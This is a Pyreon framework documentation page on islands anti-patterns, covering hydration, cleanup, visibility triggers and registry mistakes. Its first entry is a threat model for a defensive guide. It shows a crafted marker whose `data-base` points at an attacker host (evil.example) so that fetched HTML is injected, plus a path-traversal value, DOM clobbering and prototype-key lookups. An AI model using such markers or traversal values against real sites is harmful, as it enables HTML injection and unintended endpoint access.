---
title: "Islands Mistakes"
description: "Common islands mistakes in Pyreon and how to fix them."
---

> **Generated** from `.agents/rules/anti-patterns.md` (the same source as MCP `get_anti_patterns`). Each entry is a real mistake + its fix; where a detector code is listed, the linter / `pyreon doctor` / MCP `validate` catches it automatically.

### A DOM attribute must never choose the origin or path of something inserted as HTML or imported as code.

Markup that reaches a page (anything a sanitizer lets through with custom elements and `data-*`) can plant a marker, so an attribute the runtime reads back is attacker input. A server-island marker read its fragment base from `data-base`: `<pyreon-server-island data-name="x" data-base="//evil.example">` fetched `//evil.example/_pyreon/fragment/x` (that server only needs `Access-Control-Allow-Origin: *`) and inserted the response with `innerHTML` (#4768 review). Rules: the base/origin comes from code (the component's router read in its body, an explicit argument, `setServerIslandBase` with zero's build constant), never from the DOM; a value that becomes a URL path is validated (`isRoutePath` in `@pyreon/server/paths`); and **escaping into one path segment is not a containment boundary — an intermediary may decode it**: nginx's standard sub-path proxy forwards the normalised URI (`%2F` decoded, `..` resolved), so `encodeURIComponent('../../api/x')` reaches the app as `/api/x`. A name that becomes a path segment must stay one segment after decoding (`isIslandName`: no `/`, `\`, `%`, control characters or all-dots name), and every side that sees it — registration, the browser, the endpoint — applies that ONE function; the final URL is resolved against `location.origin` and refused unless same-origin; page-supplied values may only become encoded query values the same-origin endpoint verifies. The same class for code: `data-component` picks a loader with `Object.hasOwn(registry, id)`, never `registry[id]` (an inherited `constructor`/`toString` would be called as a loader). And DOM clobbering: markup with `id="X"` makes the global `X` resolve to the element (named access on Window), so trusted client configuration lives in module scope, and a `globalThis` slot shared across bundles is used only after a type check (`instanceof Map`, `typeof === 'string'`); `server-island-clobber.browser.test.ts`. Reference: `server/src/server-island.ts:activateServerIslandElement` (threat model), `server/src/client.ts` (`hydrateIslands`); locked by `server-island-client.test.tsx` ("a crafted marker cannot steer the fragment request") and `client.test.ts` (inherited `data-component`).

---

### Importing `island` from the `@pyreon/server` main barrel into client/route code

Import from `@pyreon/server/client` in any file that ships to the client (every `@pyreon/zero` route does).
  - The main barrel also exports `createHandler`/`prerender`, which pull `node:*` modules and a second `registerSingleton`. The SSG build then throws `[Pyreon] Duplicate @pyreon/server detected`, and a dual `@pyreon/core` crashes hydrated islands with `Cannot read properties of undefined (reading 'ref')`.
  - `packages/core/server/src/client.ts` re-exports `island`, `IslandOptions`, `IslandMeta`; `scripts/check-client-bundle-node-imports.ts` gates it with every other published entry.
  - Any package with a server barrel should re-export its client-safe pieces from a client-safe subentry.

---

### Island hydration that depends on the host's render or a one-shot scan

An island owns its hydration.
  - On the client, `island()` (`packages/core/server/src/island.ts`) renders only the `<pyreon-island>` marker (no children, so a hydrating host adopts the marker and never descends), then `onMount` loads the chunk and mounts per `data-hydrate` via `scheduleHydration`/`schedulePrefetch`.
  - Do not render the async component inline (a host mount cannot await it; the route error boundary swallows it) or rely on a one-shot `hydrateIslandsAuto` scan (it runs before lazy routes mount their markers).
  - Test: `e2e/zero-islands.spec.ts`.

---

### [FIXED, 2026-11] A component that is async on the server and sync on the client, hydrated against the `<!--$pas-->` comment.

Runtime-server wraps an async component's output in `<!--$pas-->…<!--$pae-->`; `island()` is async there (it awaits the loader) and returns its bare marker synchronously on the client. `hydrateComponent` consumed the range only for a Promise output, so a page hydrating an island mismatched (`expected pyreon-island, got 8`) and replaced it with an empty marker until the island's trigger fired. **Rule: the server's range markers are the component's extent whatever shape the client output takes** — a sync output hydrates inside the range (bounded by the depth-matched end marker, unclaimed nodes swept, the parent continuing after `$pae`). Any component whose server and client paths differ in sync/async needs that. Gate trap: `vite preview` serves a prerendered page only at its trailing-slash URL (`/island-demo/`); `/island-demo` is the SPA shell, where the route is client-mounted and nothing is hydrated. Reference: `runtime-dom/src/hydrate.ts:hydrateSyncOutputInAsyncRange`; locks `runtime-dom/src/tests/hydrate-sync-output-in-async-range.test.tsx` (incl. compiled `transformJSX` paths), `server/src/tests/island-in-hydrated-page.test.ts`, and the adoption spec in `e2e/zero-islands.spec.ts`.

---

### [FIXED, 2026-12] Finding the owner of a server range by the SHAPE of what a component renders (#5483).

Hydration gave the `<!--$pas-->` range to the first component it met there. In `const Outer = () => <Later />`, or behind a component that renders nothing, that is not the async one, and `Later` stayed dead: its text did not follow its signal, no handler ran, one warning in dev and none in production. Rules by shape ("pass it on when the output starts with a component") only moved the failure to the next shape. **Rule: when one place in the HTML can belong to several components, the server writes WHICH one it belongs to, and the browser counts.** The start marker carries how many components were entered at that place before the async one: `<!--$pas2-->`, no number for none (`Place` in `runtime-server/src/place.ts`). The count starts again behind every node that hydration does not skip. The browser counts at the marker (`ownsAsyncRange` in `runtime-dom/src/hydrate.ts`).
  - The string renderer, the stream and the holes of compiled templates each keep the count. A change to one of them needs all three; the fuzz compares them.
  - A component of the framework that only one side has (`HeadInjector`, `HeadProvider`, the root around an island) must not change the count: give it `_placeCount` (`core/src/place-count.ts`). A new wrapper in an entry point needs the same.
  - "Its output is the children it was given" does not tell such a wrapper apart: the async component itself may return its children, and reading `props.children` again builds the JSX twice.
  - When no component has the number, the first node takes the range, so what is behind it keeps its nodes.
  - Locks: `runtime-dom/src/tests/hydrate-async-root.test.tsx`, `hydrate-async-place-fuzz.test.tsx`, `runtime-server/src/tests/async-place.test.ts`, `head/src/tests/hydrate-async-root.test.ts`, `server/src/tests/island-root.test.tsx`.

---

### [FIXED, 2026-12] Content that waits for its hydration and has no owner (#5557).

An async component's cleanup called the cleanup of what it had hydrated, and a pending `lazy()` the same. Before the data or the chunk is there, nothing is hydrated, so that cleanup does nothing, and the server's nodes stayed: beside the fallback of an `<ErrorBoundary>`, or after a `<Show>` had closed. **Rule: whoever keeps a server range for later owns it from the start.** Its cleanup removes the range, markers included (`removeRange` in `hydrate.ts`), also when nothing in it was hydrated. Test the removal in all three states: before the answer, after it, and after a failure. An element around the component hides the bug, because the element takes everything with it. Locked by `hydrate-removed-early.test.ts`.

---

### [FIXED, 2026-12] A server marker kept as the end of something that moves.

Hydration recorded the last node of each `<For>` row, and for a row that is a still-loading `lazy()` that was the server's `<!--/$-->`. The late hydration removes that comment. The next reorder looked for an end that was gone, met the nodes it had just moved, and never finished; or, moving a row back, it took the rest of the parent along. **Rule: keep only nodes that nothing inside can remove or replace.** A text node and a server marker are not such nodes: put a comment of your own behind them (`adoptRows` in `hydrate.ts`, `renderInto` in `nodes.ts`). A loop that walks to a node it was given checks that the node is still there and says so when it is not (`moveEntryBefore`). The same holds for a captured `parent`: a late hydration asks its marker for the parent, because a `<Suspense>` may have moved the range. Locked by `hydrate-for-late-rows.test.tsx`, `for-entry-range-move.test.tsx`, `lazy-hydration-deferred.test.tsx`.

---

### [FIXED, 2026-12] `nodeType === 11` read as "already gone".

A `ShadowRoot` has the node type of a `DocumentFragment`, so the removers skipped everything that stands directly in one: a `<Show>` in `mount(app, shadowRoot)` never hid, and an unmount left the page. A shadow root has a `host`, a plain fragment has none (`detachNode` in `nodes.ts`). `instanceof Element` is the same trap: a shadow root is a valid mount target and not an element. Locked by `shadow-root.test.tsx` and its Chromium run.

---

### [FIXED, 2026-11] An async component's compiled templates built after its `await` (#4353).

`_tpl` defers its build while `_hydrationActive` is set, so each template adopts the server node at its own cursor. An async body's code after an `await` runs in a later microtask, after the synchronous walk has ended, so its `_tpl` calls built clones eagerly; the component's `.then` then hydrated that output against the `<!--$pas-->` range and every compiled element took the swap fallback (replaced by an identical node, no report; on the zero-content blog index, the header and empty state). A body that resolves before its first real `await` was unaffected, which is why the earlier async-hydration tests passed. **Rule: a window in which code builds templates that a LATER hydration step adopts must hold the template deferral until that step has run.** `hydrateComponent` takes `_holdTplDeferral()` (`template-adopt.ts`) for a pending async output over a marked range and releases it on every settle path and on unmount. The flag `_tpl` reads stays one boolean, recomputed on those cold enter/leave paths, so a mount outside hydration pays nothing; an unrelated render inside the window gets a deferred item whose first `.el` read builds the usual clone. Locks: `runtime-dom/src/tests/hydrate-async-component-tpl-adoption.test.tsx` (real compiler + SSR, late resolve, `<Suspense>`, an unrelated mount inside the window, the release on unmount) and its `.browser` twin.

---

### [FIXED, 2026-12] A state that adds a `class` or `style` only while it is on, and a server that renders the other state.

Hydration writes the props an element HAS; a key nobody renders is a key nobody takes off. Kinetic renders its hidden class and style only on a hidden element, so one the server sent hidden and the browser opened at once stayed invisible. The component that adds the key takes it off again while hydrating (`shownRef` in `kinetic/src/live-decoration.ts`). It takes off only what the server really added: the first version removed each hidden class by itself and compared `style.marginTop = 10` with what was there, which the browser ignores, so it changed elements the server had sent open. Lock: `kinetic/src/__tests__/hidden-on-the-server.test.tsx`.

---

### Deferred island hydration without the marker's context owner

Context is owner-based, and a late `hydrateRoot` has no parent owner, so `useContext()` cannot reach ancestor providers (rocketstyle crashes reading the theme: `Cannot read properties of undefined (reading 'base')`).
  - Capture `getContextOwner()` synchronously in the marker's render body (not in `onMount`), thread it through `scheduleHydration`, and mount with `runWithContextOwner(owner, () => hydrateRoot(...))` (`client.ts:hydrateIsland`). Static-islands apps pass `null`.
  - Applies to any primitive that defers a mount past the render frame. Test: `server/src/tests/island-client.test.tsx`.

---

### [FIXED, 2026-11] Observing an element that has no box (#4435).

The `visible` trigger observed the island element, then (one fix later) its element children when the island was `display: contents`. An IntersectionObserver never reports a box-less target, so an island whose content started under a further `contents` wrapper (a nested `<PyreonUI mode>` renders one) never hydrated and its chunk was never requested. **Rule: observe the first elements under the island that are not `display: contents`, at ANY depth (`client.ts:visibilityTargets`, shared with `prefetch: 'visible'`); an element hidden right now (`display: none`, closed `<details>`) is still a target and fires when shown; with no element at all (a `contents` island holding only text or nothing) observe the nearest boxed ancestor and warn once per page in dev (`[Pyreon] island "X" uses hydrate: 'visible' but nothing in it can be observed`, catalogued in `diagnose`).** Any API that needs geometry of a node the author does not control (IntersectionObserver, ResizeObserver, `getBoundingClientRect`) must say what it does when that node has no box. `interaction` is unaffected (events follow the DOM, capture phase); `idle`/`media` are layout-free. No static audit: whether a wrapper is box-less is CSS, often from a dependency. Locks: `server/src/tests/island-visible-targets.browser.test.tsx` (the class table in real Chromium) and `island-visible-targets.test.ts` — bisect-verified.

---

### [FIXED, 2026-11] Reading layout or computed style while islands are set up.

`visibilityTargets` called `getComputedStyle` for every `visible` island inside the islands module's evaluation, which usually runs before the first paint, so it forced a synchronous style recalc and a layout of the whole document there (10 ms of a 17 ms task on pyreon.dev's home page, unthrottled; Lighthouse multiplies that into Total Blocking Time). Observe the island element first and resolve its targets in the IntersectionObserver's first report, which arrives after the browser's own layout (`observeNearViewport` in `server/src/client.ts`). Any startup code that measures (`getComputedStyle`, `getBoundingClientRect`, `offset*`) has the same cost. Test: `server/src/tests/island-visible-targets.test.ts` ("reads no computed style until the observer reports").

---

### [FIXED, 2026-11] A deferred mount that drops the dispose it was handed (#4387).

`hydrateIsland` called `hydrateRoot` and discarded the unmount it returned, `scheduleHydration`'s cancel was ignored by `island()`, and the marker registered no unmount, so a client-side navigation away from an island left its `onUnmount` unrun and its effects, timers, listeners and pending triggers (IntersectionObserver, idle callback, matchMedia, interaction listeners, prefetch) alive; a chunk still loading mounted into a detached marker; a second `hydrateIslands()` hydrated a live island again. **Rule: whatever starts a root owns its end. `scheduleHydration` returns ONE idempotent dispose for every stage (cancel the trigger, drop an in-flight chunk, unmount a hydrated root and clear `data-island-hydrated`); every removal path calls it** — the `island()` marker's `onMount` cleanup (router navigation and HMR swap, `<Show>`/`<For>`, parent re-render, Suspense all unmount the marker) and the cleanup `hydrateIslands()` returns (static pages: the host owns removal it performs itself, e.g. an `innerHTML` swap — not observed, by design: no MutationObserver in the shell). Leak contract: no module-level registry; each island's state lives in its dispose closure, held by the marker's mount cleanup or the `hydrateIslands` cleanup array (emptied when called). An empty marker (client-rendered, or emptied by a previous unmount) is `mount`ed into rather than hydrated. Locks: `server/src/tests/island-lifecycle.browser.test.tsx` (every path in real Chromium, 50-navigation instance count), `island-dispose.test.tsx`, and the `#4387` specs in `e2e/zero-islands.spec.ts` (50 history round trips in a zero SSG app) — bisect-verified.

---

### Interactive markup outside an island on an islands-only page (`export const hydrate = 'islands'`, #4371)

The page never starts the app, so a handler, a signal or a `<Link>`'s client navigation outside an `island()` silently does nothing (links are full page loads there, by design). Anything interactive on such a page is an island; an island that reads context gets its providers from `startClientLazy({ islandRoot })` / `hydrateIslandsAuto(registry, { root })`, which must render ONLY its children (an element around them breaks adoption). `useLoaderData()` inside an island there has nothing to read (no loader-data blob, no router): pass what it needs as props. Locks: `e2e/zero-islands-only.spec.ts`, `zero/src/tests/client-islands-only.browser.test.ts`.

---

### Registering a `hydrate: 'never'` island in `hydrateIslands({ ... })`

The loader never runs, but the import still pulls the component into the client bundle. Drop the entry.
  - `hydrateIslandsAuto(registry)` (from `pyreon({ islands: true })`, the default) already omits never-islands; the detector targets manual registries.
  - Detected when the `island()` and `hydrateIslands` call share a file (`compiler/src/pyreon-intercept.ts:detectIslandNeverWithRegistry`); cross-file cases belong to `pyreon doctor --only islands-audit`.

**Detected by:** `island-never-with-registry-entry` — surfaced by `@pyreon/lint` / `pyreon doctor` / MCP `validate`.

---

### `hydrate: 'interaction'` for above-the-fold interactive components

Use `'load'` for anything the user interacts with on first paint.
  - `'interaction'` suits interactive content that is not visible at first paint (modals, dropdowns, command palettes).
  - Only clicks and form submits are replayed after hydration; focus, pointerenter and touchstart trigger hydration without replay.

---

### Pairing `prefetch: 'idle' | 'visible'` with `hydrate: 'load'` or `'never'`

Prefetch is a no-op there and `data-prefetch` is silently dropped. Drop the field. The canonical pairing is `hydrate: 'visible'` + `prefetch: 'idle'`.

---

### Passing children to an island that hydrates

Its props are JSON-serialized into `data-props`; children, functions, symbols and `undefined` are stripped, and the server renders a hydrating island from the same decoded props (`island.ts`; test `server/src/tests/island-server-props.test.ts`). A `hydrate: 'never'` island, and an island inside one, writes no props and keeps them all. JSX in another prop (`icon={<b>!</b>}`) arrives without its functions, and a component in it becomes `null` with an error. In development `warnLostProps` names every function that does not arrive. Render content from serializable props (for example an id the island fetches with), or move the island wrapper inside the component.

---

### Duplicate `name` across `island()` declarations

The registry is keyed by `name`, so only the first loader fires and the second island silently never hydrates. Use distinct names. `pyreon doctor --only islands-audit` reports `duplicate-name`.

---

### Nested islands

An island whose loader target also declares an `island()` is unsupported (the outer `hydrateRoot` replaces the inner subtree first). Flatten them. `pyreon doctor --only islands-audit` reports `nested-island` (`compiler/src/island-audit.ts:detectNestedIsland`).

---

### Dead islands

An `island()` in a file nothing imports never renders. Route it or delete it. Auto-registry `() => import('PATH')` counts as an import. `pyreon doctor --only islands-audit` reports `dead-island`.

---

### Cross-file registry drift

A manual `hydrateIslands({ X })` key with no matching `island()` `name` (keys are case-sensitive). Use `hydrateIslandsAuto()` with `pyreon({ islands: true })` to avoid manual sync. `pyreon doctor --only islands-audit` reports `registry-mismatch`.

---

### `content-visibility: auto` on page sections of varying height.

It skips style, layout and paint of a section until it nears the viewport, using `contain-intrinsic-size` as a placeholder height. On pyreon.dev (sections 446–2,463 px against a 900 px placeholder) it broke two things real visitors rely on: a scroll to an element in a later section (`scrollIntoView`, an in-page link) landed where the placeholders put it, then the sections in between rendered at their real height and pushed the target out of view, so a `hydrate: 'visible'` island there never hydrated; and `innerText` of a skipped section is empty (copy, reading tools). Tried for Lighthouse TBT in #4766 and removed: use it only for a long list of items of known, uniform height.

---
